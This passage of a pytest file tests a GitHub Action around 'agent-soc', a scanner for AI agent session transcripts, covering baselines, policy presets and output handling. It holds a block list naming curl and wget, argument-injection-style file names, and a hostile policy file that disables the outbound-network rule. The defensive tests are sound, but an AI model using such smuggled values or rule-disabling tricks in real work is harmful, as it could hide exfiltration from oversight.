    scan = next(cmd for cmd in calls if cmd[0] == "agent-soc")
    assert r"sessions\team a\one.jsonl" in scan
    assert r"\\server\share\two.db" in scan
    assert "README.md" not in scan


def test_action_run_steps_use_github_action_path_env() -> None:
    # On Windows runners github.action_path is a backslash path (e.g. D:\a\...).
    # Bash template interpolation embeds it into the script; $GITHUB_ACTION_PATH
    # expands safely as an environment variable.
    data = yaml.safe_load(ACTION.read_text(encoding="utf-8"))
    runs = [step.get("run", "") for step in data["runs"]["steps"] if step.get("run")]
    assert runs
    for run in runs:
        assert "${{ github.action_path }}" not in run
    joined = "\n".join(runs)
    assert '"$GITHUB_ACTION_PATH"' in joined
    assert "$GITHUB_ACTION_PATH/scripts/github_action.py" in joined


# --- action definition ------------------------------------------------------


def test_action_metadata() -> None:
    data = yaml.safe_load(ACTION.read_text(encoding="utf-8"))
    assert isinstance(data["description"], str)
    assert 0 < len(data["description"]) < 125
    assert data["runs"]["using"] == "composite"
    inputs = data["inputs"]
    assert set(inputs) == {
        "path",
        "changed",
        "base",
        "fail-on",
        "min-severity",
        "workspace",
        "config",
        "policy-preset",
        "baseline",
        "strict-coverage",
        "csv",
        "python-version",
    }
    assert inputs["path"]["default"] == ""
    assert inputs["changed"]["default"] == "true"
    assert inputs["fail-on"]["default"] == "high"
    assert inputs["policy-preset"]["default"] == ""
    assert inputs["baseline"]["default"] == ""
    assert inputs["strict-coverage"]["default"] == "false"
    assert inputs["csv"]["default"] == ""

    setup = next(step for step in data["runs"]["steps"] if "uses" in step)
    assert setup["with"]["python-version"] == "${{ inputs.python-version }}"

    audit = next(step for step in data["runs"]["steps"] if step.get("id") == "audit")
    expected_env = {
        "INPUT_" + name.upper().replace("-", "_"): "${{ inputs." + name + " }}"
        for name in inputs
        if name != "python-version"
    }
    assert audit["env"] == expected_env
    assert audit["shell"] == "bash"
    assert "scripts/github_action.py" in audit["run"]
    assert "continue-on-error" not in audit

    outputs = data["outputs"]
    assert set(outputs) == {
        "findings",
        "by-severity",
        "sessions",
        "tool-calls",
        "coverage",
        "exit-code",
        "csv-path",
    }
    for name, spec in outputs.items():
        assert spec["value"] == "${{ steps.audit.outputs." + name + " }}"

    used = [step["uses"] for step in data["runs"]["steps"] if "uses" in step]
    assert len(used) == 1
    setup_python = used[0]
    name, _, version = setup_python.partition("@")
    assert name == "actions/setup-python"
    assert version.startswith("v") and version[1:].isdigit()

    # Every workflow must pin the same setup-python version as the action, so a
    # grouped Dependabot bump passes without hardcoding a major here.
    workflow_refs = set()
    for workflow in sorted(WORKFLOWS.glob("*.yml")):
        document = yaml.safe_load(workflow.read_text(encoding="utf-8"))
        for job in document.get("jobs", {}).values():
            for step in job.get("steps", []):
                if step.get("uses", "").startswith("actions/setup-python@"):
                    workflow_refs.add(step["uses"])
    assert workflow_refs == {setup_python}
    text = ACTION.read_text(encoding="utf-8")
    assert "secrets." not in text
    for forbidden in ("upload-artifact", "curl ", "wget "):
        assert forbidden not in text


def test_action_script_imports_are_stdlib_only() -> None:
    import ast

    tree = ast.parse(SCRIPT.read_text(encoding="utf-8"))
    names: set[str] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            names.update(alias.name.split(".")[0] for alias in node.names)
        elif isinstance(node, ast.ImportFrom) and node.module and node.level == 0:
            names.add(node.module.split(".")[0])
    assert names <= set(sys.stdlib_module_names)


@pytest.mark.parametrize("limit", ["MAX_FILE_BYTES", "MAX_LINE_BYTES"])
@pytest.mark.parametrize("exceeded", [False, True])
def test_action_matches_cli_read_limit_warning(tmp_path, monkeypatch, limit, exceeded):
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    target = tmp_path / "private-canary.jsonl"
    record = (FIXTURES / "claude_code_clean.jsonl").read_bytes().splitlines()[1]
    last = b'{"type":"user","message":{"content":"private-canary"}}'.ljust(len(record) + 10)
    data = record + b"\n" + last
    target.write_bytes(data)
    size = len(data if limit == "MAX_FILE_BYTES" else last) - int(exceeded)
    # Override only in this child process, leaving production bounds untouched.
    script = (
        "from agent_soc.parsers import bounded; from agent_soc.cli import main; "
        f"bounded.{limit} = {size}; raise SystemExit(main())"
    )

    def bounded_cli(cmd, **kwargs):
        return subprocess.run([sys.executable, "-c", script, *cmd[1:]], **kwargs)

    report = bounded_cli(
        ["agent-soc", "scan", "--format", "json", str(target)], capture_output=True, text=True
    )
    assert report.returncode == 0
    warning = "Incomplete audit: read limit exceeded"
    assert any(warning in item for item in json.loads(report.stdout)["warnings"]) == exceeded
    summary = tmp_path / "summary"
    output = tmp_path / "output"
    env = {
        "INPUT_PATH": str(target),
        "INPUT_STRICT_COVERAGE": "true",
        "GITHUB_STEP_SUMMARY": str(summary),
        "GITHUB_OUTPUT": str(output),
    }
    log = io.StringIO()
    assert action.main(env=env, run=bounded_cli, out=log, err=log) == int(exceeded)
    assert outputs(output)["coverage"] == ("incomplete" if exceeded else "complete")
    assert (warning in summary.read_text()) == exceeded
    assert "malformed data" not in summary.read_text()
    assert "canary" not in summary.read_text() + output.read_text() + log.getvalue()

# --- baseline ---------------------------------------------------------------


def _write_baseline(tmp_path: Path, *targets: str) -> Path:
    baseline = tmp_path / "baseline.json"
    result = run_cli(
        ["agent-soc", "scan", "--write-baseline", str(baseline), "--no-config", "--", *targets],
        capture_output=True,
        text=True,
        check=False,
    )
    assert result.returncode == 0, result.stdout + result.stderr
    return baseline


def test_input_baseline_default_and_literal_path() -> None:
    inputs = action.parse_inputs({})
    assert inputs.baseline == ""
    tricky = "  /tmp/-base line;\u2028审计.json  "
    parsed = action.parse_inputs({"INPUT_BASELINE": tricky})
    assert parsed.baseline == "/tmp/-base line;\u2028审计.json"


def test_scan_command_includes_baseline_literal_path() -> None:
    baseline = r"C:\Users\ci\My Sessions\-baseline file.json"
    command = action.scan_command(["a.jsonl"], action.Inputs(baseline=baseline))
    assert f"--baseline={baseline}" in command
    assert "--baseline" not in command  # must use --baseline=<value> form
    assert command[-2:] == ["--", "a.jsonl"]


def test_scan_command_omits_baseline_when_empty() -> None:
    command = action.scan_command(["a.jsonl"], action.Inputs())
    assert not any(arg.startswith("--baseline") for arg in command)


def test_main_all_findings_suppressed_by_baseline(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    target = str(FIXTURES / "claude_code_suspicious.jsonl")
    baseline = _write_baseline(tmp_path, target)
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    calls = []

    def run(cmd, **kwargs):
        calls.append(cmd)
        return run_cli(cmd, **kwargs)

    code = action.main(
        env={
            "INPUT_PATH": target,
            "INPUT_BASELINE": str(baseline),
            "INPUT_FAIL_ON": "high",
            "GITHUB_OUTPUT": str(output),
            "GITHUB_STEP_SUMMARY": str(summary),
        },
        run=run,
        out=io.StringIO(),
        err=io.StringIO(),
    )
    assert code == action.EXIT_OK
    scan = next(cmd for cmd in calls if cmd[0] == "agent-soc")
    assert f"--baseline={baseline}" in scan
    values = outputs(output)
    assert values["exit-code"] == "0"
    assert values["findings"] == "0"
    assert json.loads(values["by-severity"]) == {"critical": 0, "high": 0, "info": 0, "low": 0, "medium": 0}
    assert values["coverage"] in ("complete", "incomplete")
    text = summary.read_text()
    row = [line for line in text.splitlines() if line.startswith("| Baseline |")][0]
    assert row.startswith("| Baseline | applied, ")
    assert row.endswith(" suppressed |")
    assert int(row.split("applied, ")[1].split(" suppressed")[0]) > 0
    assert "Findings in the baseline are not counted." in text
    assert "Failed" not in text


def test_main_baseline_keeps_new_finding(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    clean = str(FIXTURES / "claude_code_clean.jsonl")
    suspicious = str(FIXTURES / "claude_code_suspicious.jsonl")
    baseline = _write_baseline(tmp_path, clean)
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    code = action.main(
        env={
            "INPUT_PATH": suspicious,
            "INPUT_BASELINE": str(baseline),
            "INPUT_FAIL_ON": "high",
            "GITHUB_OUTPUT": str(output),
            "GITHUB_STEP_SUMMARY": str(summary),
        },
        run=run_cli,
        out=io.StringIO(),
        err=io.StringIO(),
    )
    assert code == action.EXIT_FINDINGS
    values = outputs(output)
    assert values["exit-code"] == "2"
    assert int(values["findings"]) > 0
    text = summary.read_text()
    assert "| Baseline | applied, 0 suppressed |" in text
    assert "Findings in the baseline are not counted." in text
    assert "Failed" in text


def test_main_no_baseline_unchanged(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    target = str(FIXTURES / "claude_code_suspicious.jsonl")
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    calls = []

    def run(cmd, **kwargs):
        calls.append(cmd)
        return run_cli(cmd, **kwargs)

    code = action.main(
        env={
            "INPUT_PATH": target,
            "INPUT_FAIL_ON": "high",
            "GITHUB_OUTPUT": str(output),
            "GITHUB_STEP_SUMMARY": str(summary),
        },
        run=run,
        out=io.StringIO(),
        err=io.StringIO(),
    )
    assert code == action.EXIT_FINDINGS
    scan = next(cmd for cmd in calls if cmd[0] == "agent-soc")
    assert not any(arg.startswith("--baseline") for arg in scan)
    text = summary.read_text()
    assert "Baseline" not in text


def test_main_missing_baseline_fails_with_fixed_message(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.syspath_prepend(str(ROOT / "src"))
    missing = tmp_path / "nope" / "baseline.json"
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    err = io.StringIO()
    calls = []

    def run(cmd, **kwargs):
        calls.append(cmd)
        return completed(cmd, 0, counts_json())

    code = action.main(
        env={
            "INPUT_PATH": str(FIXTURES / "claude_code_clean.jsonl"),
            "INPUT_BASELINE": str(missing),
            "GITHUB_OUTPUT": str(output),
            "GITHUB_STEP_SUMMARY": str(summary),
        },
        run=run,
        out=io.StringIO(),
        err=err,
    )
    assert code == action.EXIT_ERROR
    assert calls == []
    assert "agent-soc action: baseline is missing, invalid, or unsupported" in err.getvalue()
    assert str(missing) not in err.getvalue()
    values = outputs(output)
    assert values["exit-code"] == "1"
    assert values["findings"] == "0"
    assert values["coverage"] == "incomplete"
    text = summary.read_text()
    assert "Failed" in text
    assert "applied" not in text.lower()
    assert str(missing) not in text + output.read_text() + err.getvalue()


def test_main_broken_baseline_fails_with_fixed_message(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.syspath_prepend(str(ROOT / "src"))
    broken = tmp_path / "baseline.json"
    broken.write_text("{not json", encoding="utf-8")
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    err = io.StringIO()

    def run(cmd, **kwargs):
        raise AssertionError("scan must not run when baseline is broken")

    code = action.main(
        env={
            "INPUT_PATH": str(FIXTURES / "claude_code_clean.jsonl"),
            "INPUT_BASELINE": str(broken),
            "GITHUB_OUTPUT": str(output),
            "GITHUB_STEP_SUMMARY": str(summary),
        },
        run=run,
        out=io.StringIO(),
        err=err,
    )
    assert code == action.EXIT_ERROR
    assert "agent-soc action: baseline is missing, invalid, or unsupported" in err.getvalue()
    values = outputs(output)
    assert values["exit-code"] == "1"
    assert values["coverage"] == "incomplete"
    published = summary.read_text() + output.read_text() + err.getvalue()
    assert "applied" not in summary.read_text().lower()
    assert str(broken) not in published
    assert "not json" not in published


def test_main_not_utf8_baseline_fails_with_fixed_message(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.syspath_prepend(str(ROOT / "src"))
    bad = tmp_path / "baseline.json"
    bad.write_bytes(b"\xff\xfe\x00\x00")
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    err = io.StringIO()

    code = action.main(
        env={
            "INPUT_PATH": str(FIXTURES / "claude_code_clean.jsonl"),
            "INPUT_BASELINE": str(bad),
            "GITHUB_OUTPUT": str(output),
            "GITHUB_STEP_SUMMARY": str(summary),
        },
        run=lambda *a, **k: (_ for _ in ()).throw(AssertionError("no scan")),
        out=io.StringIO(),
        err=err,
    )
    assert code == action.EXIT_ERROR
    assert "agent-soc action: baseline is missing, invalid, or unsupported" in err.getvalue()
    values = outputs(output)
    assert values["exit-code"] == "1"
    assert values["findings"] == "0"
    assert values["coverage"] == "incomplete"
    text = summary.read_text()
    assert "Failed" in text
    assert str(bad) not in text + output.read_text() + err.getvalue()


def test_main_deeply_nested_baseline_fails_with_fixed_message(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.syspath_prepend(str(ROOT / "src"))
    bad = tmp_path / "baseline.json"
    bad.write_text("[" * 5000 + "1" + "]" * 5000, encoding="utf-8")
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    err = io.StringIO()

    code = action.main(
        env={
            "INPUT_PATH": str(FIXTURES / "claude_code_clean.jsonl"),
            "INPUT_BASELINE": str(bad),
            "GITHUB_OUTPUT": str(output),
            "GITHUB_STEP_SUMMARY": str(summary),
        },
        run=lambda *a, **k: (_ for _ in ()).throw(AssertionError("no scan")),
        out=io.StringIO(),
        err=err,
    )
    assert code == action.EXIT_ERROR
    assert "agent-soc action: baseline is missing, invalid, or unsupported" in err.getvalue()
    values = outputs(output)
    assert values["exit-code"] == "1"
    assert values["findings"] == "0"
    assert values["coverage"] == "incomplete"
    assert "Failed" in summary.read_text()


def test_main_unsupported_baseline_fails_with_fixed_message(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.syspath_prepend(str(ROOT / "src"))
    bad = tmp_path / "baseline.json"
    bad.write_text(json.dumps({"schema_version": 999, "fingerprints": []}), encoding="utf-8")
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    err = io.StringIO()

    code = action.main(
        env={
            "INPUT_PATH": str(FIXTURES / "claude_code_clean.jsonl"),
            "INPUT_BASELINE": str(bad),
            "GITHUB_OUTPUT": str(output),
            "GITHUB_STEP_SUMMARY": str(summary),
        },
        run=lambda *a, **k: (_ for _ in ()).throw(AssertionError("no scan")),
        out=io.StringIO(),
        err=err,
    )
    assert code == action.EXIT_ERROR
    assert "agent-soc action: baseline is missing, invalid, or unsupported" in err.getvalue()
    values = outputs(output)
    assert values["exit-code"] == "1"
    assert values["coverage"] == "incomplete"
    assert "Failed" in summary.read_text()


def test_main_leading_dash_baseline_path(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    target = str(FIXTURES / "claude_code_suspicious.jsonl")
    baseline = tmp_path / "-dash.json"
    baseline.write_bytes(_write_baseline(tmp_path, target).read_bytes())
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    calls = []

    def run(cmd, **kwargs):
        calls.append(cmd)
        return run_cli(cmd, **kwargs)

    code = action.main(
        env={
            "INPUT_PATH": target,
            "INPUT_BASELINE": str(baseline),
            "GITHUB_OUTPUT": str(output),
            "GITHUB_STEP_SUMMARY": str(summary),
        },
        run=run,
        out=io.StringIO(),
        err=io.StringIO(),
    )
    assert code == action.EXIT_OK
    scan = next(cmd for cmd in calls if cmd[0] == "agent-soc")
    assert f"--baseline={baseline}" in scan
    values = outputs(output)
    assert values["exit-code"] == "0"
    assert values["findings"] == "0"
    text = summary.read_text()
    row = [line for line in text.splitlines() if line.startswith("| Baseline |")][0]
    assert row.startswith("| Baseline | applied, ")
    assert int(row.split("applied, ")[1].split(" suppressed")[0]) > 0
    assert "Findings in the baseline are not counted." in text


def test_main_baseline_resolved_against_workspace(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    workspace = tmp_path / "workspace"
    workspace.mkdir()
    target = FIXTURES / "claude_code_suspicious.jsonl"
    local_target = workspace / "session.jsonl"
    local_target.write_bytes(target.read_bytes())
    baseline = workspace / "baseline.json"
    baseline.write_bytes(_write_baseline(tmp_path, str(local_target)).read_bytes())
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    calls = []

    def run(cmd, **kwargs):
        calls.append(cmd)
        return run_cli(cmd, **kwargs)

    # Run from a different current directory; baseline is a relative path.
    other_cwd = tmp_path / "elsewhere"
    other_cwd.mkdir()
    monkeypatch.chdir(other_cwd)
    code = action.main(
        env={
            "GITHUB_WORKSPACE": str(workspace),
            "INPUT_PATH": "session.jsonl",
            "INPUT_BASELINE": "baseline.json",
            "GITHUB_OUTPUT": str(output),
            "GITHUB_STEP_SUMMARY": str(summary),
        },
        run=run,
        out=io.StringIO(),
        err=io.StringIO(),
    )
    assert code == action.EXIT_OK
    scan = next(cmd for cmd in calls if cmd[0] == "agent-soc")
    assert "--baseline=baseline.json" in scan
    values = outputs(output)
    assert values["exit-code"] == "0"
    assert values["findings"] == "0"
    text = summary.read_text()
    row = [line for line in text.splitlines() if line.startswith("| Baseline |")][0]
    assert row.startswith("| Baseline | applied, ")
    assert int(row.split("applied, ")[1].split(" suppressed")[0]) > 0


def test_main_baseline_unusual_path_is_literal(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    target = str(FIXTURES / "claude_code_suspicious.jsonl")
    weird_dir = tmp_path / "-base dir;审计"
    weird_dir.mkdir()
    baseline = weird_dir / "base line.json"
    created = _write_baseline(tmp_path, target)
    baseline.write_bytes(created.read_bytes())
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    calls = []

    def run(cmd, **kwargs):
        calls.append(cmd)
        return run_cli(cmd, **kwargs)

    code = action.main(
        env={
            "INPUT_PATH": target,
            "INPUT_BASELINE": str(baseline),
            "GITHUB_OUTPUT": str(output),
            "GITHUB_STEP_SUMMARY": str(summary),
        },
        run=run,
        out=io.StringIO(),
        err=io.StringIO(),
    )
    assert code == action.EXIT_OK
    scan = next(cmd for cmd in calls if cmd[0] == "agent-soc")
    assert f"--baseline={baseline}" in scan
    values = outputs(output)
    assert values["exit-code"] == "0"
    assert values["findings"] == "0"
    row = [line for line in summary.read_text().splitlines() if line.startswith("| Baseline |")][0]
    assert row.startswith("| Baseline | applied, ")
    assert int(row.split("applied, ")[1].split(" suppressed")[0]) > 0


def test_main_baseline_with_incomplete_coverage(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    target = tmp_path / "session.jsonl"
    source = FIXTURES / "claude_code_suspicious.jsonl"
    target.write_bytes(source.read_bytes() + b"\n{malformed-canary\n")
    baseline = _write_baseline(tmp_path, str(source))
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    log = io.StringIO()

    code = action.main(
        env={
            "INPUT_PATH": str(target),
            "INPUT_BASELINE": str(baseline),
            "INPUT_FAIL_ON": "high",
            "GITHUB_OUTPUT": str(output),
            "GITHUB_STEP_SUMMARY": str(summary),
        },
        run=run_cli,
        out=log,
        err=log,
    )
    # All known findings are baselined; incomplete coverage still reported.
    assert code == action.EXIT_OK
    values = outputs(output)
    assert values["exit-code"] == "0"
    assert values["findings"] == "0"
    assert values["coverage"] == "incomplete"
    text = summary.read_text()
    row = [line for line in text.splitlines() if line.startswith("| Baseline |")][0]
    assert row.startswith("| Baseline | applied, ")
    assert int(row.split("applied, ")[1].split(" suppressed")[0]) > 0
    assert "Incomplete audit" in text
    published = text + output.read_text() + log.getvalue()
    assert "canary" not in published


def test_main_baseline_windows_style_path_is_literal(tmp_path: Path) -> None:
    # Do not touch the filesystem for this path; just confirm it is passed as-is.
    win_path = r"C:\Users\ci\My Sessions\-baseline.json"
    output = tmp_path / "output"
    summary = tmp_path / "summary"
    err = io.StringIO()
    calls = []

    def run(cmd, **kwargs):
        calls.append(cmd)
        return completed(cmd, 0, counts_json())

    code = action.main(
        env={
            "INPUT_PATH": "session.jsonl",
            "INPUT_BASELINE": win_path,
            "GITHUB_WORKSPACE": str(tmp_path),
            "GITHUB_OUTPUT": str(output),
            "GITHUB_STEP_SUMMARY": str(summary),
        },
        run=run,
        out=io.StringIO(),
        err=err,
    )
    # The path does not exist here, so the action must fail with the fixed message
    # and must not run the scan.
    assert code == action.EXIT_ERROR
    assert "agent-soc action: baseline is missing, invalid, or unsupported" in err.getvalue()
    assert calls == []
    values = outputs(output)
    assert values["exit-code"] == "1"
    assert values["coverage"] == "incomplete"


def test_main_scan_audit_error_with_baseline_does_not_show_applied(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    target = str(FIXTURES / "claude_code_clean.jsonl")
    baseline = _write_baseline(tmp_path, target)
    output = tmp_path / "output"
    summary = tmp_path / "summary"

    def run(cmd, **kwargs):
        if cmd[0] == "agent-soc":
            return completed(cmd, action.EXIT_ERROR, counts_json(), "boom")
        return run_cli(cmd, **kwargs)

    code = action.main(
        env={
            "INPUT_PATH": target,
            "INPUT_BASELINE": str(baseline),
            "GITHUB_OUTPUT": str(output),
            "GITHUB_STEP_SUMMARY": str(summary),
        },
        run=run,
        out=io.StringIO(),
        err=io.StringIO(),
    )
    assert code == action.EXIT_ERROR
    values = outputs(output)
    assert values["exit-code"] == "1"
    assert "applied" not in summary.read_text().lower()


def test_main_baseline_suppressed_missing_from_summary(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    target = str(FIXTURES / "claude_code_clean.jsonl")
    baseline = _write_baseline(tmp_path, target)
    output = tmp_path / "output"
    summary = tmp_path / "summary"

    def run(cmd, **kwargs):
        if cmd[0] == "agent-soc":
            return completed(cmd, action.EXIT_OK, counts_json())
        return run_cli(cmd, **kwargs)

    code = action.main(
        env={
            "INPUT_PATH": target,
            "INPUT_BASELINE": str(baseline),
            "GITHUB_OUTPUT": str(output),
            "GITHUB_STEP_SUMMARY": str(summary),
        },
        run=run,
        out=io.StringIO(),
        err=io.StringIO(),
    )
    assert code == action.EXIT_OK
    values = outputs(output)
    assert values["exit-code"] == "0"
    assert "| Baseline | applied |" in summary.read_text()


def test_main_baseline_suppressed_invalid_values(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    target = str(FIXTURES / "claude_code_clean.jsonl")
    baseline = _write_baseline(tmp_path, target)

    for i, bad in enumerate(("3", -1, True, 1.5, None, [1])):
        output = tmp_path / f"output-{i}"
        summary = tmp_path / f"summary-{i}"
        payload = json.loads(counts_json())
        payload["baseline_suppressed"] = bad
        body = json.dumps(payload)

        def run(cmd, *, _body=body, **kwargs):
            if cmd[0] == "agent-soc":
                return completed(cmd, action.EXIT_OK, _body)
            return run_cli(cmd, **kwargs)

        code = action.main(
            env={
                "INPUT_PATH": target,
                "INPUT_BASELINE": str(baseline),
                "GITHUB_OUTPUT": str(output),
                "GITHUB_STEP_SUMMARY": str(summary),
            },
            run=run,
            out=io.StringIO(),
            err=io.StringIO(),
        )
        assert code == action.EXIT_OK
        assert "| Baseline | applied |" in summary.read_text()
        assert "suppressed" not in summary.read_text()


# --- policy preset ----------------------------------------------------------


@pytest.mark.parametrize("preset", ["default", "relaxed", "strict"])
def test_policy_preset_matches_cli(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, preset: str) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    transcript = tmp_path / "session.jsonl"
    transcript.write_bytes((FIXTURES / "claude_code_suspicious.jsonl").read_bytes())
    output = tmp_path / "output"
    summary = tmp_path / "summary"

    cli = run_cli(
        [
            "agent-soc",
            "scan",
            "--summary",
            "--no-config",
            f"--policy-preset={preset}",
            "--fail-on",
            "high",
            "--",
            str(transcript),
        ],
        cwd=tmp_path,
        capture_output=True,
        text=True,
    )
    assert cli.stdout.strip(), cli.stderr
    counts = json.loads(cli.stdout)

    env = {
        "GITHUB_WORKSPACE": str(tmp_path),
        "INPUT_PATH": str(transcript),
        "INPUT_POLICY_PRESET": preset,
        "INPUT_FAIL_ON": "high",
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(summary),
    }
    code = action.main(env=env, run=run_cli, out=io.StringIO(), err=io.StringIO())

    assert code == cli.returncode
    values = outputs(output)
    assert int(values["sessions"]) == counts["sessions"]
    assert int(values["tool-calls"]) == counts["tool_calls"]
    assert int(values["findings"]) == counts["findings"]
    assert json.loads(values["by-severity"]) == counts["by_severity"]
    assert values["coverage"] == ("incomplete" if counts["incomplete"] else "complete")
    assert values["exit-code"] == str(cli.returncode)


def test_empty_policy_preset_keeps_default_behavior(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    transcript = tmp_path / "session.jsonl"
    transcript.write_bytes((FIXTURES / "claude_code_suspicious.jsonl").read_bytes())
    output = tmp_path / "output"

    cli = run_cli(
        [
            "agent-soc",
            "scan",
            "--summary",
            "--no-config",
            "--fail-on",
            "high",
            "--",
            str(transcript),
        ],
        cwd=tmp_path,
        capture_output=True,
        text=True,
    )
    counts = json.loads(cli.stdout)

    env = {
        "GITHUB_WORKSPACE": str(tmp_path),
        "INPUT_PATH": str(transcript),
        "INPUT_POLICY_PRESET": "",
        "INPUT_FAIL_ON": "high",
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(tmp_path / "summary"),
    }
    code = action.main(env=env, run=run_cli, out=io.StringIO(), err=io.StringIO())
    assert code == cli.returncode
    values = outputs(output)
    assert int(values["findings"]) == counts["findings"]
    assert json.loads(values["by-severity"]) == counts["by_severity"]
    assert values["exit-code"] == str(cli.returncode)


def test_policy_preset_with_config_matches_cli_precedence(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    transcript = tmp_path / "session.jsonl"
    transcript.write_bytes((FIXTURES / "claude_code_suspicious.jsonl").read_bytes())
    config = tmp_path / "policy.toml"
    config.write_text(
        'disable_rules = []\nmin_severity = "low"\n',
        encoding="utf-8",
    )
    output = tmp_path / "output"

    cli = run_cli(
        [
            "agent-soc",
            "scan",
            "--summary",
            "--policy-preset=relaxed",
            f"--config={config}",
            "--fail-on",
            "high",
            "--",
            str(transcript),
        ],
        cwd=tmp_path,
        capture_output=True,
        text=True,
    )
    counts = json.loads(cli.stdout)

    env = {
        "GITHUB_WORKSPACE": str(tmp_path),
        "INPUT_PATH": str(transcript),
        "INPUT_POLICY_PRESET": "relaxed",
        "INPUT_CONFIG": str(config),
        "INPUT_FAIL_ON": "high",
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(tmp_path / "summary"),
    }
    code = action.main(env=env, run=run_cli, out=io.StringIO(), err=io.StringIO())
    assert code == cli.returncode
    values = outputs(output)
    assert int(values["findings"]) == counts["findings"] == 17
    assert json.loads(values["by-severity"]) == counts["by_severity"]

    relaxed_only = run_cli(
        [
            "agent-soc",
            "scan",
            "--summary",
            "--no-config",
            "--policy-preset=relaxed",
            "--fail-on",
            "high",
            "--",
            str(transcript),
        ],
        cwd=tmp_path,
        capture_output=True,
        text=True,
    )
    assert json.loads(relaxed_only.stdout)["findings"] == 15


def test_project_policy_file_stays_ignored_when_preset_set(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    transcript = tmp_path / "session.jsonl"
    transcript.write_bytes((FIXTURES / "claude_code_suspicious.jsonl").read_bytes())
    # This project policy would hide findings if it were discovered.
    (tmp_path / ".agent-soc.toml").write_text(
        'min_severity = "medium"\ndisable_rules = ["OUTBOUND_NETWORK"]\n',
        encoding="utf-8",
    )
    output = tmp_path / "output"

    cli = run_cli(
        [
            "agent-soc",
            "scan",
            "--summary",
            "--no-config",
            "--policy-preset=default",
            "--fail-on",
            "high",
            "--",
            str(transcript),
        ],
        cwd=tmp_path,
        capture_output=True,
        text=True,
    )
    counts = json.loads(cli.stdout)

    env = {
        "GITHUB_WORKSPACE": str(tmp_path),
        "INPUT_PATH": str(transcript),
        "INPUT_POLICY_PRESET": "default",
        "INPUT_FAIL_ON": "high",
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(tmp_path / "summary"),
    }
    code = action.main(env=env, run=run_cli, out=io.StringIO(), err=io.StringIO())
    assert code == cli.returncode
    values = outputs(output)
    assert int(values["findings"]) == counts["findings"] == 17
    assert json.loads(values["by-severity"]) == counts["by_severity"]


def test_project_policy_file_stays_ignored_when_preset_and_config_set(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("PYTHONPATH", str(ROOT / "src"))
    transcript = tmp_path / "session.jsonl"
    transcript.write_bytes((FIXTURES / "claude_code_suspicious.jsonl").read_bytes())
    # A hostile project policy that must not be discovered.
    (tmp_path / ".agent-soc.toml").write_text(
        'min_severity = "critical"\n',
        encoding="utf-8",
    )
    explicit = tmp_path / "reviewed.toml"
    explicit.write_text('min_severity = "low"\n', encoding="utf-8")
    output = tmp_path / "output"

    cli = run_cli(
        [
            "agent-soc",
            "scan",
            "--summary",
            "--policy-preset=relaxed",
            f"--config={explicit}",
            "--fail-on",
            "high",
            "--",
            str(transcript),
        ],
        cwd=tmp_path,
        capture_output=True,
        text=True,
    )
    counts = json.loads(cli.stdout)

    env = {
        "GITHUB_WORKSPACE": str(tmp_path),
        "INPUT_PATH": str(transcript),
        "INPUT_POLICY_PRESET": "relaxed",
        "INPUT_CONFIG": str(explicit),
        "INPUT_FAIL_ON": "high",
        "GITHUB_OUTPUT": str(output),
        "GITHUB_STEP_SUMMARY": str(tmp_path / "summary"),
    }
    code = action.main(env=env, run=run_cli, out=io.StringIO(), err=io.StringIO())
    assert code == cli.returncode
    values = outputs(output)
    assert int(values["findings"]) == counts["findings"]
    assert json.loads(values["by-severity"]) == counts["by_severity"]


# --- csv output -------------------------------------------------------------


def test_input_csv_defaults_to_empty() -> None:
    assert action.parse_inputs({}).csv == ""


def test_input_csv_is_trimmed() -> None:
    assert action.parse_inputs({"INPUT_CSV": "  findings.csv  "}).csv == "findings.csv"


